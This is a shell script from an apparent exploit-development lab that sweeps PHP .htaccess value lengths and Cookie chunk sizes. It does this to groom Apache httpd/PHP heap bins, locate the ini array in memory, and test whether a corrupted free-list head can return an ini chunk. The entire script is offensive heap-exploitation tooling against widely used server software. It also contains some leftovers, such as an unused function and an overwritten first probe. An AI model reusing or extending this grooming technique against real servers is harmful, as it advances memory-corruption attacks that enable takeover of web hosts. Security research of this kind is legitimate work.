#!/bin/sh
# Ruler-length sweep. The ini entries in the lab .htaccess all carry a 26-char ruler value, so they
# sit in the 0x38 bin while the Cookie chain chunks follow -cklen. Making a ruler the same length as
# the Cookie value puts both in one bin, which is what a corrupted next-free-slot needs in order to
# hand back an ini chunk.
#
# For each length this starts httpd twice: once to locate the ini array by needle (no address has to
# be guessed, the array moves with the ruler length) and once to read the request-segment free-list
# words. A HIT is a free-list head that lands inside the ini array's own span.
#
#   sh tmp/lab/rlscan.sh "24 32 40 48 64"
#   env PORT (8137), CKFILE (tmp/lab/ck-v5.hex), Q (free-lists window), GROOM (26)
set -eu
ROOT=$(pwd)
LENS=${1:-"24 32 40 48 64"}
PORT=${PORT:-8137}
CKFILE=${CKFILE:-$ROOT/tmp/lab/ck-v5.hex}
GROOM=${GROOM:-26}
Q=${Q:-7ffff7000080:120}
CK=$(tr -d '\n\r ' < "$CKFILE")
HT="$ROOT/tmp/lab/htdocs/.htaccess"
ORIG=$(mktemp)
cp "$HT" "$ORIG"
OUT=${OUT:-tmp/lab/rlscan.txt}
: > "$OUT"

# DIRECTIVES stays in sync with the ruler file: one php_value per ruler letter.
DIRECTIVES='session.name:name
session.save_path:save_path
session.serialize_handler:serialize_handler
session.referer_check:referer_check
session.cookie_path:cookie_path
session.cookie_domain:cookie_domain
session.cookie_samesite:cookie_samesite
session.cache_limiter:cache_limiter
include_path:include_path
default_charset:default_charset
mbstring.internal_encoding:mbstring.internal_encoding
session.upload_progress.prefix:upload_progress.prefix
session.upload_progress.name:upload_progress.name
session.sid_length:sid_length
session.sid_bits_per_character:sid_bits_per_character
session.gc_maxlifetime:gc_maxlifetime
session.cookie_lifetime:cookie_lifetime
session.cookie_secure:cookie_secure
session.use_strict_session:use_strict_session
session.use_cookies:use_cookies
session.use_only_cookies:use_only_cookies
session.cache_expire:cache_expire
session.gc_divisor:gc_divisor
session.gc_probability:gc_probability
max_execution_time:max_execution_time
html_errors:html_errors'

write_htaccess() {
    # The ruler's first character names the entry and the filler makes the value exactly $1 long, so
    # a two-character needle finds one specific ini entry.
    awk -v L="$1" 'BEGIN {
        keys = "ABCDEFGHIJKLMNOPQRSTUVWXYZ"
        n = 0
        while (getline line < "'"$2"'") {
            if (line == "") continue
            split(line, kv, ":")
            key = substr(keys, n + 1, 1)
            ruler = key
            while (length(ruler) < L) ruler = ruler "a"
            print "php_value " kv[1] " \"" ruler "\""
            n++
        }
    }' /dev/null > "$HT"
}

DFILE=$(mktemp)
cat > "$DFILE" <<EOF
$DIRECTIVES
EOF

for L in $LENS; do
    COUNT="${COUNT:-26}" NAMELEN="${NAMELEN:-0}" sh "$ROOT/tmp/lab/setruler.sh" "$L" "$HT"
    # A single letter is enough: the len-word filter in the span picker drops the other matches, and
    # this way the locator does not depend on what character setruler.sh pads with.
    NEEDLES=$(printf '%s' 'A,B,C,D,E,F,G,H,I,J,K,L,M,N,O,P,Q,R,S,T,U,V,W,X,Y,Z')
    LOC=$(PORT="$PORT" CK="$CK" OUT="tmp/lab/rls-$L-loc" TLS="${TLS:-}" \
        PPATH="/heap.php?pre=0x8&post=0x8&n=$NEEDLES" SHAPE="-ckgroom $GROOM -cklen $L" \
        sh "$ROOT/tmp/lab/oneprobe.sh" 2>&1 || true)
    # pre/post are cast with (int), so they must be decimal. The real ini entry is the hit whose 24
    # leading bytes are refcount, hash and len, so the last group of head must be the ruler length
    # rendered little-endian; that filter drops the copies that sit inside other strings.
    PAT=$(awk -v L="$L" 'BEGIN {
        v = L; s = ""
        for (i = 0; i < 8; i++) { b = v % 256; v = int(v / 256); s = s sprintf("%02x", b) }
        for (i = length(s); i > 0; i--) r = r substr(s, i, 1)
        print r
    }')
    NEEDLES='Aa,Ba,Ca,Da,Ea,Fa,Ga,Ha,Ia,Ja,Ka,La,Ma,Na,Oa,Pa,Qa,Ra,Sa,Ta,Ua,Va,Wa,Xa,Ya,Za'
    # The ini values live in the persistent mapping, not the brk heap, so the needles are searched in
    # an absolute window (alen is (int)-cast, hence decimal).
    # -cklen may differ from the ruler length: CKLEN lets one bin be probed against several array sizes.
    CL=${CKLEN:-$L}
    # arange walks several windows, so the search is not limited to the first 16 KB of the mapping.
    ARANGE=${ARANGE:-7ffff7000000:100000:4000}
    LOC=$(PORT="$PORT" CK="$CK" OUT="tmp/lab/rls-$L-loc" TLS="${TLS:-}" \
        PPATH="/heap.php?arange=$ARANGE&alen=16384&pre=24&post=8&max=200&n=$NEEDLES" SHAPE="-ckgroom $GROOM -cklen $CL" \
        sh "$ROOT/tmp/lab/oneprobe.sh" 2>&1 || true)
    # head= holds three 16-hex words, so the len word is field 7.
    pick() {
        printf '%s\n' "$LOC" | awk -v n="$1" -v pat="$PAT" \
            '$1=="HIT" && $2==n && $7 == pat { split($4, kv, "="); print kv[2]; exit }'
    }
    # Take the array's own span from every hit whose len word matches, so any entry count works.
    SPAN=$(printf '%s\n' "$LOC" | awk -v pat="$PAT" '
        $1=="HIT" && $7 == pat { split($4, kv, "="); a = strtonum("0x" kv[2])
                                 if (n++ == 0 || a < lo) lo = a
                                 if (a > hi) hi = a }
        END { if (n) printf "%x %x %d", lo, hi, n }')
    LO=$(printf '%s' "$SPAN" | cut -d' ' -f1)
    ZA=$(printf '%s' "$SPAN" | cut -d' ' -f2)
    CNT=$(printf '%s' "$SPAN" | cut -d' ' -f3)
    if [ -z "$LO" ]; then
        printf "L%-3s ck%-3s no ini entries found\n" "$L" "$L" >> "$OUT"
        continue
    fi
    HI=$(awk -v a="$ZA" -v L="$L" 'BEGIN { printf "%x", strtonum("0x" a) + L }')
    HEADS=$(PORT="$PORT" CK="$CK" OUT="tmp/lab/rls-$L-q" TLS="${TLS:-}" \
        PPATH="/heap.php?q=$Q" SHAPE="-ckgroom $GROOM -cklen $CL" \
        sh "$ROOT/tmp/lab/oneprobe.sh" 2>&1 || true)
    printf '%s\n' "$HEADS" > "tmp/lab/rls-$L-q.txt"
    HITS=$(printf '%s\n' "$HEADS" | awk -v lo="$LO" -v hi="$HI" -v L="$L" '$1=="Q"{
        v = strtonum("0x" $3)
        if (v >= strtonum("0x" lo) - 0x18 && v <= strtonum("0x" hi) + L) printf "%s=%s ", substr($2,7), $3
    }' | tr -s ' ')
    # stride is the per-entry chunk size, and head98 is the 56-byte bin head even when it misses.
    STR=$(awk -v a="$LO" -v b="$ZA" 'BEGIN { printf "%x", (strtonum("0x" b) - strtonum("0x" a)) / 25 }')
    H98=$(printf '%s\n' "$HEADS" | awk '$2 ~ /000098$/ { print $3; exit }')
    printf "L%-3s ck%-3s ini=%s..%s stride=%s head98=%s %s\n" "$L" "$CL" "$LO" "$HI" "$STR" "${H98:-none}" "${HITS:-none}" >> "$OUT"
done
cp "$ORIG" "$HT"
echo "RLSCANDONE" >> "$OUT"
cat "$OUT"
